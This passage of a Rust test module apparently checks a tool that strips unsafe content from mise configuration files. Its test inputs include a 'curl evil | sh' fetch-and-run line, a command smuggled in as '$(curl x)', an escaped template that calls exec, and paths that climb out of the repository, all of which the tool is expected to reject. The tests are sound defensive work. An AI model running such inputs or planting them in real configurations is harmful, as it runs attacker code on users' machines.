        assert_eq!(
            keys,
            BTreeSet::from(["tools", "monorepo_root", "monorepo", "task_config", "tasks"]),
            "{out}"
        );
        assert!(
            !out.contains("rm -rf") && !out.contains("SECRET") && !out.contains("evil"),
            "{out}"
        );
        assert!(!out.contains("{{") && !out.contains("git::"), "{out}");
        // An include that climbs out of the repository names nothing.
        assert!(!out.contains("../up"), "{out}");
        assert_eq!(doc["tasks"]["build"].as_table().unwrap().len(), 1, "{out}");
        assert!(doc["tasks"].get("plain").is_none(), "{out}");
        // `keep` leaves a declaration out.
        let out = config(
            "mise.toml",
            text,
            Some(&[]),
            &BTreeSet::new(),
            &mut |name, _| name == "node",
        )
        .unwrap();
        assert!(!out.contains("github:a/b") && !out.contains("jq"), "{out}");
    }

    /// An included file's tools are written into the configuration that
    /// includes it, below its own and below a later include's, and nothing
    /// else of the file or of the `include` key reaches the tree.
    #[test]
    fn included_tools_are_written_into_the_including_configuration() {
        let text = "include = ['a.toml', 'b.toml']\n[tools]\njq = '1.7.1'\nnode = '{{ env.X }}'\n";
        let a = "[tools]\njq = '1.6'\nshfmt = '3.8.0'\nnode = '22'\n[env]\nSECRET = '1'\n[hooks]\nenter = 'curl x'\n".to_owned();
        let b = "[tools]\nshfmt = '3.9.0'\nyq = '4.44.1'\n".to_owned();
        let out = config("mise.toml", text, Some(&[a, b]), &BTreeSet::new(), &mut all).unwrap();
        let doc: toml_edit::DocumentMut = out.parse().unwrap();
        let tools: BTreeMap<&str, &str> = doc["tools"]
            .as_table()
            .unwrap()
            .iter()
            .map(|(name, spec)| (name, spec.as_str().unwrap()))
            .collect();
        // The configuration's own `jq` wins, the later file's `shfmt` wins,
        // and a templated declaration still hides an included one.
        assert_eq!(
            tools,
            BTreeMap::from([("jq", "1.7.1"), ("shfmt", "3.9.0"), ("yq", "4.44.1")]),
            "{out}"
        );
        assert_eq!(doc.iter().count(), 1, "{out}");
        assert!(!out.contains("include") && !out.contains("SECRET"), "{out}");
        // An include the Count does not follow leaves the configuration
        // without tools.
        let out = config("mise.toml", text, None, &BTreeSet::new(), &mut all).unwrap();
        assert!(!out.contains("tools") && !out.contains("include"), "{out}");
    }

    /// Only a literal path inside the repository, to a file the checkout
    /// holds whose keys mise takes in an included file, is followed.
    #[test]
    fn an_include_is_followed_only_to_a_checked_file() {
        let held = |path: &str| match path {
            "config/tools.toml" => Some("[tools]\njq = '1'\n".to_owned()),
            "config/settings.toml" => Some("[settings]\nexperimental = true\n".to_owned()),
            "config/broken.toml" => Some("[tools\n".to_owned()),
            _ => None,
        };
        let of = |include: &str| {
            fragments("mise.toml", &format!("include = {include}\n"), &held).map(|f| f.len())
        };
        assert_eq!(of("['config/tools.toml']"), Some(1));
        assert_eq!(of("'config/tools.toml'"), Some(1));
        assert_eq!(
            fragments("mise.toml", "[tools]\n", &held).map(|f| f.len()),
            Some(0)
        );
        for include in [
            "['config/missing.toml']",
            "['config/settings.toml']",
            "['config/broken.toml']",
            "['config/tools.toml', 'git::https://example.com/x.git//mise.toml']",
            "['https://example.com/mise.toml']",
            "['/etc/mise/config.toml']",
            "['~/tools.toml']",
            "['../tools.toml']",
            "['{{ env.HOME }}/tools.toml']",
            "[1]",
        ] {
            assert_eq!(of(include), None, "{include}");
        }
        assert_eq!(
            fragments(
                "app/mise.toml",
                "include = ['../config/tools.toml']\n",
                &held
            )
            .map(|f| f.len()),
            Some(1)
        );
    }

    #[test]
    fn a_refused_task_keeps_the_file_refused() {
        let out = config(
            "mise.toml",
            "[tasks.x]\ntools = { jq = ['1', '2'] }\n",
            Some(&[]),
            &BTreeSet::new(),
            &mut all,
        )
        .unwrap();
        assert!(out.contains("tools = \"refused by mise\""), "{out}");
        assert!(
            patchula_mise::tasks::task_tools_refusal(
                &out.parse::<toml_edit::DocumentMut>().unwrap()["tasks"]["x"]["tools"]
            )
            .is_some()
        );
    }

    #[test]
    fn a_file_task_keeps_its_merged_header_tools_only() {
        let text = "#!/bin/bash\n#MISE description = 'x'\n#MISE tools = { jq = '1.7.1' }\n#MISE tools.\"github:a/b\".version = '2'\n#MISE run = 'evil'\ncurl evil | sh\n";
        let out = file_task(text, &mut all).unwrap();
        assert_eq!(
            out,
            "#!/bin/sh\n#MISE tools = { jq = \"1.7.1\", \"github:a/b\" = { version = \"2\" } }\n"
        );
        assert!(file_task("#!/bin/sh\necho hi\n", &mut all).is_none());
        // An entry that does not parse keeps mise refusing.
        let out = file_task("#MISE tools = { jq = \n", &mut all).unwrap();
        assert!(out.contains("#MISE unparsed = ["), "{out}");
    }

    /// The header's last `extends` names the template, and a `tools` mise
    /// drops still leaves the template applying, as mise merges the header.
    #[test]
    fn a_file_task_keeps_the_template_its_merged_header_extends() {
        let text = "#!/bin/sh\n#MISE extends = 'first'\n#MISE tools.jq = '1.7.1'\n#MISE extends = 'last'\n";
        assert_eq!(
            file_task(text, &mut all).unwrap(),
            "#!/bin/sh\n#MISE tools = { jq = \"1.7.1\" }\n#MISE extends = \"last\"\n"
        );
        let refused = "#!/bin/sh\n#MISE extends = 'base'\n#MISE tools.jq = ['1', '2']\n";
        assert_eq!(
            file_task(refused, &mut all).unwrap(),
            "#!/bin/sh\n#MISE extends = \"base\"\n"
        );
    }

    #[test]
    fn an_idiomatic_version_file_holds_one_version() {
        assert_eq!(idiomatic_version("20.10.0\n"), Some("20.10.0"));
        assert_eq!(idiomatic_version("# c\nv20\n\n"), Some("v20"));
        assert_eq!(idiomatic_version("20\n21\n"), None);
        assert_eq!(idiomatic_version("$(curl x)\n"), None);
    }

    /// An include or `config_roots` path stays only when it resolves inside
    /// the repository from every directory mise may resolve it from.
    #[test]
    fn a_path_that_leaves_the_repository_names_nothing() {
        for (bases, path, kept) in [
            (&[""][..], "tasks.toml", true),
            (&[""], "tasks/*.toml", true),
            (&["sub"], "../tasks.toml", true),
            (&["sub", "sub/deep"], "../tasks.toml", true),
            (&[""], "../tasks.toml", false),
            (&["sub"], "../../tree/mise-tasks/evil.toml", false),
            (&["a/b/c"], "../../../../x", false),
            (&["sub/deep", ""], "../x", false),
            (&["a/b"], "**/../../x", false),
            (&["a/b"], "*/..", false),
            (&["a"], "{..,x}/evil.toml", false),
            (&[""], "/etc/mise/tasks.toml", false),
            (&[""], "~/tasks.toml", false),
            (&[""], "{{ env.HOME }}/x", false),
            (&[""], "git::https://example.com/x.git//tasks.toml", false),
            (&[""], "https://example.com/tasks.toml", false),
            (&["a"], "a\\..\\..\\x", false),
        ] {
            assert_eq!(
                patchula_mise::resolve::inside(bases, path),
                kept,
                "{bases:?} {path}"
            );
        }
        // A `conf.d` folder's includes resolve from its own folder too.
        assert_eq!(
            patchula_mise::resolve::bases("mise/conf.d/x/mise.toml"),
            ["", "mise/conf.d/x"]
        );
        assert_eq!(
            patchula_mise::resolve::bases("sub/.config/mise.toml"),
            ["sub", "sub/.config"]
        );
    }

    /// A `path:` version or a task tool's `path` points mise at a directory
    /// that may lie outside the tree, so such a declaration is not written.
    #[tokio::test]
    async fn a_local_path_is_not_handed_to_mise() {
        let spec = |text: &str| {
            toml_edit::Document::parse(format!("x = {text}"))
                .unwrap()
                .into_mut()["x"]
                .clone()
        };
        for text in [
            "'path:../../tree/bin'",
            "['1.0.0', 'path:/opt/x']",
            "{ path = '../../tree' }",
            "[{ version = '1' }, { path = '/x' }]",
        ] {
            assert!(admitted("jq", &spec(text)).await.is_err(), "{text}");
        }
        assert!(admitted("jq", &spec("'1.7.1'")).await.is_ok());
    }

    #[test]
    fn lockfile_platforms_are_the_names_mise_validates() {
        for name in [
            "linux-x64",
            "macos-arm64",
            "linux-x64-musl",
            "windows-x64-msvc",
            "linux-x64-musl-baseline",
        ] {
            assert!(platform(name), "{name}");
        }
        for name in [
            "linux",
            "darwin-arm64",
            "linux-x64-evil",
            "linux-x64,macos",
            "../x",
            "",
        ] {
            assert!(!platform(name), "{name}");
        }
    }

    /// Settings come from the configurations mise loads where it runs: that
    /// directory's and those above it, for no environment or the lockfile's.
    #[test]
    fn settings_come_from_the_configurations_mise_loads() {
        assert!(loaded("mise.toml", "sub", None));
        assert!(loaded("sub/mise.toml", "sub", None));
        assert!(loaded(".config/mise.toml", "", None));
        assert!(!loaded("other/mise.toml", "sub", None));
        assert!(!loaded("sub/deeper/mise.toml", "sub", None));
        assert!(!loaded("mise.ci.toml", "", None));
        assert!(loaded("mise.ci.toml", "", Some("ci")));
        let files = [
            (
                "mise.toml".to_owned(),
                "[settings]\nlockfile_platforms = ['linux-x64']\n".to_owned(),
            ),
            ("sub/mise.toml".to_owned(), "[tools]\n".to_owned()),
        ];
        assert_eq!(
            setting(files.iter().map(|(p, t)| (p, t)), "lockfile_platforms").unwrap(),
            Some(vec!["linux-x64".to_owned()])
        );
        let clash = [
            (
                "mise.toml".to_owned(),
                "[settings]\nlockfile_platforms = ['linux-x64']\n".to_owned(),
            ),
            (
                "sub/mise.toml".to_owned(),
                "[settings]\nlockfile_platforms = ['macos-arm64']\n".to_owned(),
            ),
        ];
        assert!(setting(clash.iter().map(|(p, t)| (p, t)), "lockfile_platforms").is_err());
        let odd = [(
            "mise.toml".to_owned(),
            "[settings]\nlockfile_platforms = 'linux-x64'\n".to_owned(),
        )];
        assert!(setting(odd.iter().map(|(p, t)| (p, t)), "lockfile_platforms").is_err());
    }

    /// A template behind TOML escapes is one mise decodes and renders: the
    /// tree rebuilds every value from what it decodes to and drops one that
    /// holds a template, keys included.
    #[test]
    fn an_escaped_template_is_seen_decoded() {
        let text = "[tools]\njq = \"\\u007b\\u007b exec(command='x') \\u007d\\u007d\"\n\"http:a\" = { version = '1', url = \"\\u007b% if true %\\u007dx\" }\n\"http:b\" = { version = '1', \"\\u007b\\u007bk\\u007d\\u007d\" = 'v' }\nyq = \"4.\\u0034\"\n";
        let mut seen = Vec::new();
        let out = config(
            "mise.toml",
            text,
            Some(&[]),
            &BTreeSet::new(),
            &mut |name, spec| {
                seen.push((name.to_owned(), spec.to_string()));
                true
            },
        )
        .unwrap();
        assert_eq!(seen.len(), 1, "{seen:?}");
        assert_eq!(seen[0].0, "yq");
        assert!(out.contains("yq = \"4.4\""), "{out}");
        assert!(!out.contains("u007b") && !out.contains("{{"), "{out}");
    }

    /// An include or `config_roots` path that may name a sidecar file of the
    /// tree is dropped: the file, a directory above it, or a glob over it.
    #[test]
    fn a_path_into_a_sidecar_names_nothing() {
        let files: BTreeSet<String> = [".mise/locks/npm-x/1.0.0/package.json".to_owned()].into();
        for (path, reached) in [
            (".mise/locks/npm-x/1.0.0/package.json", true),
            (".mise/locks", true),
            (".mise", true),
            (".mise/locks/*/1.0.0/*.json", true),
            ("**/*.toml", true),
            (".", true),
            ("tasks.toml", false),
            (".mise/tasks", false),
        ] {
            assert_eq!(
                patchula_mise::resolve::reaches(&[""], path, &files),
                reached,
                "{path}"
            );
        }
        assert!(patchula_mise::resolve::reaches(
            &["sub"],
            "../.mise/locks",
            &files
        ));
        let text = "[task_config]\nincludes = ['.mise/locks/npm-x/1.0.0/evil.toml', 'tasks.toml']\n[monorepo]\nconfig_roots = ['.mise/locks/npm-x/1.0.0', 'packages/api']\n";
        let out = config("mise.toml", text, Some(&[]), &files, &mut all).unwrap();
        assert!(!out.contains(".mise/locks"), "{out}");
        assert!(
            out.contains("tasks.toml") && out.contains("packages/api"),
            "{out}"
        );
    }

    #[test]
    fn safe_mode_refusals_fail_up_front() {
        for (spec, refused) in [
            ("{ version = \"1.0\", install_env = { A = \"1\" } }", true),
            ("{ version = \"1.0\", version_expr = \"x\" }", true),
            ("{ version = \"1.0\", version_date_expr = \"x\" }", true),
            (
                "{ version = \"1.0\", version_date_next_expr = \"x\" }",
                true,
            ),
            ("{ version = \"1.0\", checksum_expr = \"x\" }", true),
            (
                "{ version = \"1.0\", url = \"file:///srv/x.tar.gz\" }",
                true,
            ),
            (
                "{ version = \"1.0\", platforms = { linux-x64 = { url = \"file:///x\" } } }",
                true,
            ),
            (
                "{ version = \"1.0\", url = \"https://example.test/x\" }",
                false,
            ),
        ] {
            let doc: toml_edit::DocumentMut = format!("tool = {spec}\n").parse().unwrap();
            assert_eq!(unlockable(&doc["tool"]).is_some(), refused, "{spec}");
        }
    }
}
